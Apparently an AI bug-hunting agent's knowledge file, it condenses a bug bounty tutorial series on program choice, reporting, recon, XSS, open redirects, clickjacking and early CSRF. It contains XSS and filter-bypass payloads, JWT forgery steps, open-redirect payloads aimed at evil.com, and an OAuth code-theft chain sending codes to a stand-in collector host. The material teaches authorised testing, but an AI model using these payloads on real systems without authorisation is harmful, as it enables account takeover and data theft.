# Bug Bounty Bootcamp — parts 1–25

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## Bug Bounty Bootcamp: Part 1 - Picking a Bug Bounty Program
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-1-picking-a-program/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-1-picking-a-program.md
relevance: web-bb-support
### Topics (complete)
- Key Takeaways — program = authorized, scoped invitation; asset type is the first filter; scope is law; private/VDP/large-scope beat crowds.
- What is a bug bounty program / why they exist — crowdsourced testing; history (Netscape 1995, Mozilla 2004, Google 2010, Facebook 2011, HackerOne/Bugcrowd 2012); "program" = bounty operation, not org security program.
- Which asset types can you hack — social sites, general web apps, mobile, APIs, source/executables, hardware/IoT; required skills vs competition.
- Platform or self-hosted — HackerOne/Bugcrowd/Intigriti/Synack/Cobalt vs Google/Apple/Meta/GitHub self-hosted; trade-offs table.
- How to read program metrics — Scope (asset + vuln scope), Payout amounts (VDP vs paid), Response time.
- Public vs private programs — earning invites via reputation, tutorials/CTFs, no spam, professionalism.
- Quick comparison of popular programs — HackerOne / Meta / GitHub sample scope, payout, response times.
- How should a beginner pick a program — VDPs first, large scope, fast response, program reputation; red flags.
- Good practice & pitfalls — read policy first, never out of scope, match asset to skill, don't program-hop.
- Hands-on practice / FAQ / references — read 5 policies, build a shortlist file, read disclosed reports.
### Techniques, checks & commands
- Program-selection rubric (score each candidate before committing):
  - Asset type vs skills: social sites (proxy, XSS, IDOR, JS) = high competition; general web apps = medium; mobile (cert-pinning bypass, reversing, crypto) = lower; APIs = spikes when a new API version ships (watch for v2/v3 launches); source code/binaries (code review, fuzzing) = low; hardware/IoT (RE, wireless, needs device) = lowest. Rule: higher entry barrier → fewer dupes.
  - Asset scope: list in-scope vs out-of-scope hosts verbatim (e.g. dev./test. often excluded). Out-of-scope testing = illegal + #1 cause of N/A.
  - Vulnerability scope — typical exclusions to pre-filter leads: self-XSS, clickjacking, missing headers/best-practice, DoS, known-vulnerable libs with no working exploit, unproven scanner output.
  - Payout: VDP (no cash; reputation/swag) vs paid (low ~$50–500, critical $10k+; Apple up to $1M). Check payout table.
  - Response/triage time: prefer fast (e.g. H1 ≈5h respond/≈15h triage; GitHub ≈11h/≈23h as samples) — fast feedback loop.
  - Program reputation: read disclosed reports for fair pay, respectful treatment, no severity-downplaying.
- Red flags to skip a program: long response times, consistently low bounties, PR-only narrow scope, team downplays severity to avoid paying.
- Beginner strategy: VDPs first (ignored by money hunters, build reputation → private invites); large-scope programs (obscure overlooked surface); fast response.
- Private-invite mechanics: reputation points from valid high-impact bugs on public programs; some platforms grant invites via tutorials/CTF (HackerOne); spam/non-issues lower score; rudeness → bans across companies.
- Self-hosted discovery: search "<Company_Name> bug bounty program"; benefit = direct line to engineers; cost = no mediation.
- Discipline: one program, dig deep (no program-hopping); keep a shortlist notes file (program, asset type, scope size, paid/VDP, response time, rationale).
- Severity references: HackerOne severity/CVSS calculator, Bugcrowd VRT, FIRST CVSS v3.1; safe-harbor via disclose.io.
### Maps to
- methodology/cards/recon/pentesting-methodology.md (engagement selection/orient), engagement `scope.md` gate; skills `scope`, `bug-bounty`, `bb-methodology`, `bugcrowd-reporting` (VRT).

## Bug Bounty Bootcamp: Part 2 - Sustaining Your Success: Reports, Relationships and Bug Slumps
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-2-writing-reports/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-2-writing-reports.md
relevance: web-bb-support
### Topics (complete)
- Key Takeaways — 8-part report; write for a stranger; severity ≠ impact; report states; conflict handling; dismissal reasons; bug slumps.
- What makes a report that gets triaged — 8 parts: title, summary, severity, steps to reproduce, PoC, impact/attack scenario, mitigation, validate.
- 1 Descriptive title — what + where + likely severity in one line.
- 2 Clear summary — endpoint, params, how found, what attacker gains.
- 3 Honest severity — Low/Medium/High/Critical table; severity is relative to business.
- 4 Explicit steps to reproduce — prerequisites + numbered steps; vagueness → "need more info".
- 5 Proof of concept — CSRF HTML, crafted XML/DOCX, short video.
- 6 Impact & attack scenario — realistic worst case, no hypotheticals.
- 7 Possible mitigations — optional, only if root cause understood.
- 8 Validate the report — follow own steps, open own PoC.
- Report template — copyable markdown template with CVSS vector line.
- CVSS in ten seconds — AV/AC/PR/UI/C/I/A dropdowns, paste vector string.
- Report states — need more info, informative, duplicate, N/A, triaged, resolved.
- Handling conflict — fix own mistakes, re-argue with evidence, severity via scenarios, payout calmly, mediation, respect final call.
- Why reports get dismissed — out of scope, company doesn't care, unchained minor bugs, poor impact communication, duplicates.
- Building relationships with security teams — validated reports only, learn team style, support through resolution/retests.
- Bug slumps — break, build skill, fresh angle.
- Good practice & pitfalls; hands-on; FAQ; references.
### Techniques, checks & commands
- Title formula: "[Vuln type] on [endpoint] leads to [impact]" — e.g. "IDOR on /api/change_password lets any user take over any account" (not "IDOR on a Critical Endpoint").
- Summary formula: "The [endpoint] takes [params]. It fails to [missing check], so [who] can [do what] by [how]. Discovered via [tool/flow]."
- Severity line: `Severity: High` + `CVSS: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` (= 8.1 High) — paste the vector so the scoring is auditable. Unauth remote ATO → Critical; self-only info leak → Low.
- Severity calibration examples: Low = open redirect usable only for phishing; Medium = CSRF on password change (or a high bug that's hard to exploit); High = open redirect that steals OAuth tokens; Critical = SQLi → RCE on prod.
- Business-relative severity: same data class differs per business (birth date trivial on dating site, serious on job site — discrimination); banking data ≈ always high. Rate to what the company values.
- Steps to reproduce: state prerequisites ("create accounts A and B"), number every click/request, show the intercepted request, the single changed param (A's value → B's), and the observable proving it.
- PoC: attach poc.html / request.txt / screen recording; inline exact req/resp with own session redacted.
- Impact section: narrate the attacker's realistic worst case + mitigating/aggravating factors + blast radius; do not overstate.
- Mitigation: only if root cause understood; direction not code (e.g. "verify user_id belongs to session; reject + log").
- Pre-submit validation: re-run own repro steps, open own PoC files, check every URL.
- Style: business document; verbose on substance, no greetings/jokes/leetspeak/memes.
- Report-state playbook: Need more info → revise/answer; Informative → log it, chain later; Duplicate → help, try to escalate into separate bigger bug; N/A → move on; Triaged → stay responsive; Resolved → paid (paid programs). Only triaged/resolved pay.
- Conflict decision tree: was there a mistake? yes → corrected follow-up fast; no → re-explain validity with evidence; severity dispute → walk real attack scenarios; payout dispute → ask reasoning, argue calmly; still stuck → platform mediation; respect final decision; never demand money without explanation.
- Dismissal reducers: re-read scope repeatedly; learn the business; CHAIN minor bugs before reporting (open redirect → SSRF / OAuth token theft / ATO instead of solo informative); write impact clearly; cut dupes with large scopes, private programs, deep recon, unique methodology.
- Keep an "informatives log" — dismissed findings are future chain links.
- Relationship: no spam/pestering; read the team's disclosed reports to match detail/media expectations; help verify fixes; accept paid retests.
- Bug-slump reset: 1) break, 2) build skill (OWASP WSTG/MSTG, a new technique or recon angle, CTFs), 3) fresh angle — rotate a few targets, hunt specific bug classes, look for weird behavior to chain.
### Maps to
- skills `bb-doctrine-reporting`, `report-writing`, `report`, `triage`, `validate`, `triage-validation`, `bugcrowd-reporting`, `chain`; methodology/SEVERITY-RUBRIC.md, methodology/FINDING-LIFECYCLE.md (no vuln card).

## Bug Bounty Bootcamp: Part 3 - How the Internet Works (for Hackers)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-3-how-the-internet-works/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-3-how-the-internet-works.md
relevance: web-bb-support
### Topics (complete)
- Key Takeaways — client/server, DNS/ports, HTTP structure, encoding≠encryption, session vs token auth, JWT forgery, SOP.
- Client-server model — browser requests HTML/CSS/JS/media; servers also expose APIs.
- DNS and ports — DNS = phone book; ports 0–65535 (80 HTTP, 443 HTTPS, 25 mail, 21 FTP).
- HTTP request and response — methods GET/POST/PUT/DELETE/OPTIONS; request line+headers+body; response status+headers+body.
- What status codes tell a hacker — 2xx/3xx/4xx/5xx recon meaning.
- Encoding is not encryption — base64/base64url, hex, URL encoding; decode everything.
- Sessions vs tokens — server-side session ID cookie vs signed self-contained token.
- JSON Web Tokens — header.payload.signature; forgery paths (alg none, HMAC/RSA confusion, weak key, key leak, readable payload).
- JWT quick-test checklist — 8 checks.
- Same-Origin Policy — scheme+host+port; reads blocked, sends allowed; bending SOP underlies CORS/XSS/postMessage.
- Learning to program — scripting (Python/shell) + reading JS for hidden endpoints/keys.
- Good practice, hands-on, FAQ, references.
### Techniques, checks & commands
- Hunter-relevant request headers: `Host`, `User-Agent`, `Cookie`, `Referer`, `Authorization`. Response headers that shape surface: `Set-Cookie` (flags HttpOnly/Secure), `Location` (redirect target → open redirect), `Access-Control-Allow-Origin` (CORS), `Content-Security-Policy`, `X-Frame-Options` (clickjacking).
- Status-code triage: 3xx = open-redirect/auth-flow surface; 401/403 = access-controlled resource → try bypass; 404 vs non-404 = existence map; 500 = stack traces/internal structure leak.
- Method enumeration: `OPTIONS` asks which methods are allowed; PUT/DELETE exist beyond GET/POST.
- Decode every opaque blob (CyberChef, Burp Decoder Smart Decode): base64 (`A–Z a–z 0–9 + /`, `=` padding), base64url (`-`/`_`, no padding — JWTs), hex, URL `%XX`. Encoding ≠ encryption ≠ hashing.
- JWT recognition: three base64url segments split by dots, often `Authorization: Bearer` or a cookie.
- JWT quick-test checklist: decode all parts (jwt.io/CyberChef) and note alg + claims; sensitive claims (email, role, internal IDs) = info leak; `"alg":"none"` + strip signature; flip claim (`role:user`→`role:admin`) keeping old signature (signature not verified); RS256 → HS256 signed with the public key (key confusion); crack weak HMAC secret offline `hashcat -m 16500`; expired/reused token still accepted (no exp/replay checks); chain LFI/XXE/SSRF to read the signing key file then sign anything.
- Impact: forging `role:admin` or another user's ID = account takeover.
- SOP same-origin test: only identical scheme+host+port (http vs https, sub. host, :8080 all differ). Cross-origin requests still carry cookies; SOP blocks reading the response — CORS misconfig/XSS/postMessage are SOP-bending classes.
- Read the site's JavaScript for hidden endpoints, client-side logic flaws, leaked keys.
### Maps to
- methodology/cards/vuln/hacking-jwt-json-web-tokens.md, methodology/cards/vuln/cors-bypass.md, methodology/cards/vuln/403-and-401-bypasses.md, methodology/cards/vuln/open-redirect.md; skills `jwt`, `cors`, `special-http-headers`.

## Bug Bounty Bootcamp: Part 4 - Environment Setup and Traffic Interception with Burp
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-4-environment-and-burp/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-4-environment-and-burp.md
relevance: web-bb-support
### Topics (complete)
- Key Takeaways — Unix OS, proxy as core, Burp Community, CA cert, five modules, notes.
- Which OS — Kali Linux/macOS; Kali ships Burp, DirBuster, Gobuster, Wfuzz; Windows → VM/WSL.
- Why a proxy is the heart of web hacking — intercept/modify; IDOR example `GET /emails/USER_ID`; Burp vs OWASP ZAP.
- Setting up Burp — Community vs Pro; embedded Chromium vs Firefox manual proxy `127.0.0.1:8080`.
- Reading HTTPS: install Burp CA — `http://burp`, Firefox Authorities import, trust to identify websites; troubleshooting.
- Which Burp modules — Proxy, Intruder, Repeater, Decoder, Comparer; Send to…; Copy URL / Copy as curl / Copy to file.
- Your first bug end to end: an IDOR — two accounts, swap order ID in Repeater, confirm, document, escalate via enumeration.
- Recon starter kit — subfinder/amass, httpx, ffuf/Gobuster, nuclei, waybackurls/gau, FoxyProxy.
- How to take notes — potential vulns, progress, vuln knowledge; per-target folders; Sublime/Obsidian/XMind; backup.
- Good practice, hands-on, FAQ, references (BApps: Autorize, Param Miner, Turbo Intruder, Logger++).
### Techniques, checks & commands
- Proxy setup: Burp listens `127.0.0.1:8080`; embedded browser = zero config; Firefox Manual proxy all protocols → 127.0.0.1:8080; browse `http://burp` → download CA → Firefox Privacy & Security → Certificates → Authorities → import, tick "Trust this CA to identify websites", restart.
- Troubleshooting "Burp sees nothing": CA missing/mis-imported, or proxy not at 127.0.0.1:8080. Verify: Intercept On → visit site → Forward → page loads.
- Tamper sanity check: change `Accept-Language: de` on a Google request → German page = you can modify traffic.
- Module roles: Proxy (live intercept), Repeater (single request, manual variations, filter bypass — "thinking"), Intruder (payload positions; brute-force password, enumerate IDs — "volume"), Decoder (decode → tweak → re-encode tokens), Comparer (diff two responses to see a single param's effect). Save evidence via right-click Copy URL / Copy as curl command / Copy to file.
- First IDOR loop: two accounts A/B → browse as A → intercept private-data request (e.g. `GET /api/orders/1024`) → note B's ID (2048) → Repeater swap to `/api/orders/2048` with A's cookie → B's data returned = IDOR. Sequential IDs → note enumerability in impact (system floor: prove with one object, don't dump).
- Recon starter kit: `subfinder`/`amass` (subdomains), `httpx` (liveness/title/tech), `ffuf`/`gobuster` (content), `nuclei` (templates), `waybackurls`/`gau` (historical URLs), FoxyProxy (proxy toggling). Automation = coverage; bugs come from understanding + chaining.
- Hygiene: Intercept off by default; separate browser for target vs research (clean history); write notes as you go.
- Notes structure: per-target folder → endpoints, new/hidden features, recon results, weird behaviors & minor bugs (chain fuel), draft reports/PoCs; plus vuln-knowledge notes (concept, impact, steps, sample PoC); track tested vs untested features to avoid re-testing; central storage + backups.
### Maps to
- methodology/cards/tool/burp-suite.md, methodology/cards/vuln/idor.md, methodology/cards/recon/external-recon-methodology.md; skills `idor`, `web2-recon`, `bb-browser-ops` (system uses Chrome direct + HAR, not an intercepting proxy — Floor §1.7).

## Bug Bounty Bootcamp: Part 5 - Web Hacking Reconnaissance
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance.md
relevance: osint-recon
### Topics (complete)
- Key Takeaways — recon is leverage; company understanding; subdomain enum highest value; liveness+tech; content/param discovery; JS goldmine; continuous.
- What is recon / why it matters — pipeline scope→assets→liveness/tech→content/params→history+JS→prioritized list (loop via monitoring); stay in scope.
- Understanding scope and the company — wildcard `*.example.com`, exclusions; acquisitions/subsidiaries, business model/money flows, tech stack (jobs, eng blogs, GitHub).
- Enumerating subdomains — passive (CT logs, search engines, passive DNS) vs active (wordlist brute, permutation); combine + dedupe + resolve.
- Which hosts are alive / what they run — httpx/httprobe; Wappalyzer, Nuclei tech templates, whatweb; screenshots gowitness/EyeWitness.
- Discovering hidden content and parameters — ffuf/feroxbuster/Gobuster + SecLists; backup/config extensions; Arjun/ParamSpider/x8; rate limits.
- Why historical URLs and JavaScript matter — wayback/gau/katana; JS bundles → endpoints, params, secrets, internal hosts; LinkFinder/getJS/trufflehog; grep patterns.
- Turning recon into a plan — group by app/tech, flag unusual, rank by impact, pick entry points.
- Tools of the Trade — 15-stage tool table + pipeline diagram; `anew` for diffs.
- Command & payload cheat sheet — 7-step runnable pipeline + gf/unfurl one-liners.
- Good practice & pitfalls; hands-on; FAQ (passive vs active; why recon; JS worth it; staying out of trouble; continuous).
### Techniques, checks & commands
- Company research before enumeration: acquisitions/subsidiaries (folded into parent scope but less hardened), revenue-adjacent features (payments, subscriptions, data) = highest impact, tech stack from job postings / engineering blogs / GitHub repos.
- Subdomain sources: CT logs (crt.sh), passive DNS/APIs (subfinder, amass passive, assetfinder, findomain, github-subdomains); active brute (puredns, shuffledns, massdns, ffuf, amass active); permutations (gotator, dnsgen, altdns: `api`→`api-staging`, `api2`). Merge all, `sort -u`, resolve (dnsx/massdns).
- Pipeline (verbatim commands):
  - `subfinder -d example.com -all -silent | anew subs.txt`
  - `amass enum -passive -d example.com -silent | anew subs.txt`
  - `assetfinder --subs-only example.com | anew subs.txt`
  - `puredns bruteforce /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt example.com -r resolvers.txt | anew subs.txt`
  - `cat subs.txt | dnsx -silent -a -resp | anew resolved.txt`
  - `cat subs.txt | httpx -silent -title -tech-detect -status-code -ip | tee live.txt`
  - `naabu -list resolved.txt -top-ports 1000 -silent | tee ports.txt`; `gowitness scan file -f live.txt`
  - `katana -u https://example.com -jc -d 3 -silent | anew urls.txt`; `gau --subs example.com | anew urls.txt`
  - `cat urls.txt | grep -Eo 'https?://[^ ]+\.js' | httpx -silent | tee jsfiles.txt`; `python3 LinkFinder.py -i "$u" -o cli`; `trufflehog filesystem ./jsdump --only-verified`
  - `ffuf -u https://target.example.com/FUZZ -mc all -fc 404 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt`
  - `cat live.txt | nuclei -silent -severity low,medium,high,critical`
- URL-corpus mining: `gf redirect` (open-redirect candidates), `gf ssrf`, `gf xss`; `unfurl keys | sort -u` (every param name seen).
- `anew` appends only new lines → re-run pipeline and diff = continuous monitoring backbone.
- Tech fingerprint → expected bug: old WordPress → plugin CVEs; specific Java framework → deserialization; verbose error page → info disclosure. Screenshot at scale to spot login panels, dashboards, defaults.
- Content discovery: wordlists SecLists `directory-list`, `raft`; backup/config extensions `.bak .old .zip .sql .env`; API-specific wordlists for routes.
- Hidden parameters (IDOR/SSRF/injection sources): Arjun, x8, ParamSpider; wordlist SecLists `burp-parameter-names`.
- JS grep patterns: `api_key`, `apikey`, `authorization`, `s3.amazonaws.com`, `firebaseio.com`, internal `.internal`/`.corp` hostnames, full URL paths. Tools: subjs, LinkFinder, SecretFinder, getJS, `katana -jc`, trufflehog, gitleaks, nuclei exposures.
- Other tools by stage: ports naabu/nmap/masscan; screenshots gowitness/aquatone/EyeWitness; crawling katana/hakrawler/gospider; cloud/OSINT cloud_enum, shodan, censys, Google dorks; glue anew/unfurl/jq/gf.
- Triage rules: group by app/tech; flag non-prod names (`dev`, `staging`, `uat`, `internal`), odd ports, outdated versions, exposed panels, verbose errors; rank auth/money/user data/admin first.
- Floor-aligned: throttle fuzzing (no prod degradation), tools surface out-of-scope assets — never test them; keep raw output per target to diff over time.
### Maps to
- methodology/cards/recon/external-recon-methodology.md, methodology/cards/recon/fuzzing.md, methodology/cards/recon/github-leaked-secrets.md, methodology/RECON.md (top-level); skills `web2-recon`, `bb-doctrine-recon`, `web-fuzzing`, `subdomain`.

## Bug Bounty Bootcamp: Part 6 - Cross-Site Scripting (XSS)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-6-cross-site-scripting-xss/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-6-cross-site-scripting-xss.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — 3 types, stored most severe, marker→context, escalate past alert, defenses.
- What is XSS / why it matters — input rendered as code in site origin; alert(1) = confirmation not impact.
- Three types — reflected / stored / DOM table with trigger and typical severity.
- How to find XSS — unique marker into every input; context decides payload (HTML body, attribute, script block, URL/href); DOM source→sink tracing.
- Escalating impact — session/token theft, act as victim, ATO chains (read CSRF token → change email), stored XSS reaching staff/admins.
- Bypassing filters and WAFs — obstacle→bypass table; context-specific encoding insight.
- Prevention — context-aware encoding, framework escaping (avoid dangerouslySetInnerHTML, DOMPurify), CSP, HttpOnly.
- Tools of the Trade — Burp, DOM Invader, dalfox, XSStrike, kxss/Gxss, knoxss, blind-XSS collectors, arjun, DOMPurify; workflow diagram.
- Command & payload cheat sheet — reflection finders, dalfox, context payloads, filter bypasses, impact PoCs.
- Good practice & pitfalls; hands-on; FAQ (types; why not alert; bypass; React; prevention).
### Techniques, checks & commands
- Detection: inject a unique harmless marker (e.g. `xss7391`) into every param, header, form field; locate it in the response; note context. Include non-obvious inputs: `User-Agent`, `Referer`, search filters, error messages, JSON rendered client-side.
- Context payloads (system floor: prove with `console.log`/DOM marker, not alert dialogs):
  - HTML body: `<script>alert(document.domain)</script>`, `<img src=x onerror=alert(document.domain)>`, `<svg onload=alert(document.domain)>`, `<body onload=...>`
  - Attribute: `"><svg onload=alert(1)>`, `"><img src=x onerror=alert(1)>`, `" onmouseover="alert(1)`, `" autofocus onfocus=alert(1) x="`
  - Inside `<script>` string: `';alert(1)//`, `</script><svg onload=alert(1)>`
  - href/URL: `javascript:alert(1)`
  - No `<script>`/no parens: `<img src=x onerror="alert`1`">`, `<svg onload=alert&lpar;1&rpar;>`, `onerror=alert;throw 1`, `<x onclick=alert(1) id=x tabindex=1>`
- Filter/WAF bypass table: `<script>` blocked → img/svg/body handlers; case-sensitive → `<ScRiPt>`, `oNeRRoR`; parens blocked → template literal / `throw`; quotes stripped → backticks / quoteless; `javascript:` filtered → `javascript&#58;`, whitespace/newline inside scheme; single HTML-encode → look for double-decoding or a JS/attr context with different encoding; WAF signatures → fragment/encode, rare vectors, DOM sinks the WAF never sees.
- Key insight: filters guard one context/keyword — when the marker is encoded in one spot, check if the same value is reused raw elsewhere on the page; HTML encoding doesn't protect `javascript:` URLs or unquoted attributes.
- DOM XSS: sources `location`, `location.hash`, `document.URL`, `document.referrer`, `window.name`, `postMessage` data → sinks `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`, jQuery `.html()`; use Burp DOM Invader / DevTools.
- Tool workflow: `cat urls.txt | kxss` (flags unfiltered `" ' < >`), `cat urls.txt | Gxss -c 50 -o reflected.txt`; `dalfox url "https://target/search?q=FUZZ" --deep-domxss --blind https://your.collab`; `echo URL | dalfox pipe`; XSStrike (WAF-aware context payloads); knoxss (paid); blind-XSS collectors (XSS Hunter-style) for admin-panel stored XSS; arjun for more reflection points. Automate reflection, hand-craft impact in Repeater.
- Escalation ladder (reference; system floor limits proof to benign marker on own accounts, no exfil): non-HttpOnly cookie read; tokens in `localStorage`/page vars; authenticated API calls as victim; read page CSRF token then POST email change (`fetch('/account',{credentials:'include'})` → regex `csrf"\s*value="([^"]+)` → POST `/account/email`); add SSH key/transfer funds/grant role; stored XSS in tickets/profiles reaching staff/admin tools.
- Self-XSS (only in own session/console) is usually invalid unless another user can be made to trigger it.
- Severity: reflected Medium–High (needs a click), stored High–Critical (auto-fires), DOM Medium–High.
- Framework escape hatches to audit: React `dangerouslySetInnerHTML`, direct DOM manipulation, user data into `href`/`src`, rendering unsanitized HTML.
- Defenses to note in reports: context-aware output encoding, auto-escaping, DOMPurify, CSP blocking inline + unknown origins, HttpOnly.
### Maps to
- methodology/cards/vuln/xss-cross-site-scripting.md, methodology/cards/vuln/dom-xss.md, methodology/cards/vuln/content-security-policy-csp-bypass.md, methodology/cards/tool/dom-invader.md, methodology/cards/vuln/xss-information-exfiltration-payload.md; skills `xss`, `csp-bypass`.

## Bug Bounty Bootcamp: Part 7 - Open Redirects
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-7-open-redirects/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-7-open-redirects.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — unvalidated redirect from input; param- and header-based; low alone, chains to phishing/OAuth/Referer leak; bypassable naive validation; prevention.
- What is an open redirect — destination stored in a param and trusted.
- Where they come from — parameter-based, Referer/Host header-based, client-side `window.location = param`.
- Finding and confirming — hunt params (login/logout/SSO/continue), point off-site, check `Location` or JS navigation; confirm final destination through the full chain.
- Why they matter (escalation) — phishing, OAuth code/token theft, Referer secret leak, SSRF allowlist bypass.
- Bypassing weak validation — weak check → bypass table; server vs browser URL-parsing differential; `@` and `//` workhorses.
- Prevention — no URL params (token/ID map), relative-only allowlist with real parser, exact host allowlist, exact OAuth redirect_uri.
- Tools of the Trade — gf redirect, wayback/gau/katana, Burp Repeater/Intruder, OpenRedireX, nuclei redirect templates, qsreplace, Collaborator/interactsh; workflow.
- Command & payload cheat sheet — at-scale harvest/test pipeline, OpenRedireX, bypass payload list, OAuth-code-theft chain.
- Good practice & pitfalls; hands-on; FAQ.
### Techniques, checks & commands
- Redirect param names: `next`, `url`, `return`, `returnUrl`, `redirect`, `dest`, `continue`, `goto`, `rurl`, `callback`. Prioritize those on `/login`, `/logout`, `/sso`, OAuth `redirect_uri`.
- Sources: query/body params; headers `Referer`/`Host` used to build the redirect; client JS `window.location = param` (no `Location` header — still counts).
- Confirm: 3xx + `Location` pointing at your host OR JS navigation; follow the full chain, some apps bounce internally or strip the value — verify the browser actually lands on your domain.
- At-scale pipeline: `cat urls.txt | gf redirect | qsreplace 'https://your.collab' | httpx -silent -location -mc 301,302,303,307,308 | grep -i 'your.collab'`; `python3 openredirex.py -l redirect-urls.txt -p payloads.txt --keyword FUZZ`.
- Weak check → bypass: "contains trusted.com" → `https://evil.com/trusted.com`, `https://trusted.com.evil.com`, `evil.com?x=trusted.com`; "starts with /" → `//evil.com`, `/\evil.com`, `/\/evil.com`; "starts with https://trusted.com" → `https://trusted.com@evil.com`; blocks http(s):// → `//evil.com`, `\/\/evil.com`, `https:evil.com`; decodes once → `%2f%2fevil.com`, `%252f`; strips `../` → backslash/path normalization tricks; prefix allowlist → open redirect on an allowlisted domain or a subdomain you control.
- Full bypass payload list: `//evil.com`, `https://evil.com`, `/\evil.com`, `/\/evil.com`, `https:evil.com`, `https://trusted.com@evil.com`, `https://trusted.com.evil.com`, `https://evil.com/trusted.com`, `https://evil.com?x=trusted.com`, `%2f%2fevil.com`, `%252f%252fevil.com`, `/%0d/evil.com`, `////evil.com`, `https://trusted.com%2f%2f..%2f%2fevil.com`, `javascript:alert(document.domain)` (client-side sinks → XSS).
- Escalation: phishing on trusted domain (low); OAuth chain — `https://provider/authorize?client_id=...&response_type=code&redirect_uri=https://allowed.target.com/cb?next=//your.collab` → `?code=` lands on collector → token exchange on own test account = ATO; Referer leakage of URL/page tokens to attacker host; redirect-based SSRF allowlist bypass.
- Severity rule: don't over-claim a bare redirect (often low/informational) — lead with the chain.
- Fix guidance: map server-side token/ID to destination; relative paths only, reject scheme, `//`, `\`, `@`, validate with a real URL parser; exact parsed-host allowlist; OAuth exact `redirect_uri` match (no wildcard subpaths/starts-with).
### Maps to
- methodology/cards/vuln/open-redirect.md, methodology/cards/vuln/oauth-to-account-takeover.md, methodology/cards/vuln/url-format-bypass.md, methodology/cards/vuln/referer-header-and-referrer-policy.md, methodology/cards/vuln/ssrf-server-side-request-forgery.md; skills `open-redirect`, `oauth`.

## Bug Bounty Bootcamp: Part 8 - Clickjacking
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-8-clickjacking/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-8-clickjacking.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — UI redressing via transparent iframe; needs one-click state change + session carried; real-browser proof; SameSite/framebusters kill PoCs; variants; XFO/CSP defenses.
- What is clickjacking — framed genuine logged-in page + decoy; no injection needed.
- How the overlay works — framing + CSS deception (opacity, position, z-index, pointer-events); align at low opacity then zero.
- Finding and proving it — header check → frame it → sensitive action fires with cookies.
- Variants — classic, multi-step/likejacking, drag-and-drop, cursorjacking, keystroke redressing.
- Why PoCs fail — SameSite Lax/Strict, framebusting JS (sandbox bypass), actions needing password/CSRF token/confirmation.
- Prevention — CSP frame-ancestors, X-Frame-Options DENY/SAMEORIGIN, SameSite, per-route protection.
- Tools — Burp Clickbandit, Burp/nuclei header checks, plain HTML + browser, DevTools cookies, curl -I; workflow.
- Cheat sheet — curl header grep, PoC template, sandbox framebuster test, 4-point verification checklist.
- Good practice & pitfalls; hands-on; FAQ (missing XFO enough? action not firing; vs CSRF; defenses; still pays?).
### Techniques, checks & commands
- Header check per sensitive route (protection is per-response; homepage protected says nothing about `/account/delete`): `curl -sI https://target/account/delete | grep -iE 'x-frame-options|content-security-policy'` — no XFO and no `frame-ancestors` = framable (necessary, not sufficient).
- PoC template: `iframe{position:absolute;top:0;left:0;width:1000px;height:800px;opacity:0.0;z-index:2}` (set 0.1 while aligning) + `#decoy{position:absolute;top:410px;left:300px;z-index:1}` + `<iframe src="https://target/account/delete">`. Burp Clickbandit records one click and emits an aligned PoC.
- Framebuster pattern `if (top !== self) top.location = self.location`; test `<iframe sandbox="allow-forms allow-scripts allow-same-origin" src=...>` (often still blocked in modern browsers; without allow-top-navigation the bust fails).
- Verification checklist before reporting: (1) renders in frame, (2) sensitive one-click action exists (delete account, change email, confirm payment, authorize OAuth app), (3) fires while logged in, (4) DevTools → Application/Network shows session cookie actually sent cross-site (not stripped by `SameSite=Lax/Strict`).
- Dead-ends to document as refutation: SameSite blocks cookie in frame; framebuster breaks out; action needs password/CSRF token/confirmation a click can't supply.
- Variants: multi-step (follow → confirm aligned clicks), drag-and-drop (drag data out of/into framed app), cursorjacking (fake offset cursor), keystroke redressing (hidden input captures typing).
- Report rule: never report "XFO missing" alone; lead with the concrete action + impact; ship a single self-contained HTML PoC. Floor: never click destructive controls on real accounts — prove on own test account with a non-destructive state change.
### Maps to
- methodology/cards/vuln/clickjacking.md, methodology/cards/vuln/hacking-with-cookies.md (SameSite), methodology/cards/vuln/csrf-cross-site-request-forgery.md; skill `clickjacking`.

## Bug Bounty Bootcamp: Part 9 - Cross-Site Request Forgery (CSRF)
source: https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-9-cross-site-request-forgery-csrf/  ·  file: knowledge/3bdo-fathi/bug-bounty-bootcamp/bug-bounty-bootcamp-part-9-cross-site-request-forgery-csrf.md
relevance: web-bb-core
### Topics (complete)
- Key Takeaways — forged authenticated state change; cookies auto-attached; PoC forms; weak token/SameSite bypasses; escalate to ATO; defenses.
- Why cookies make CSRF possible — ambient credentials; read-only endpoints not targets.
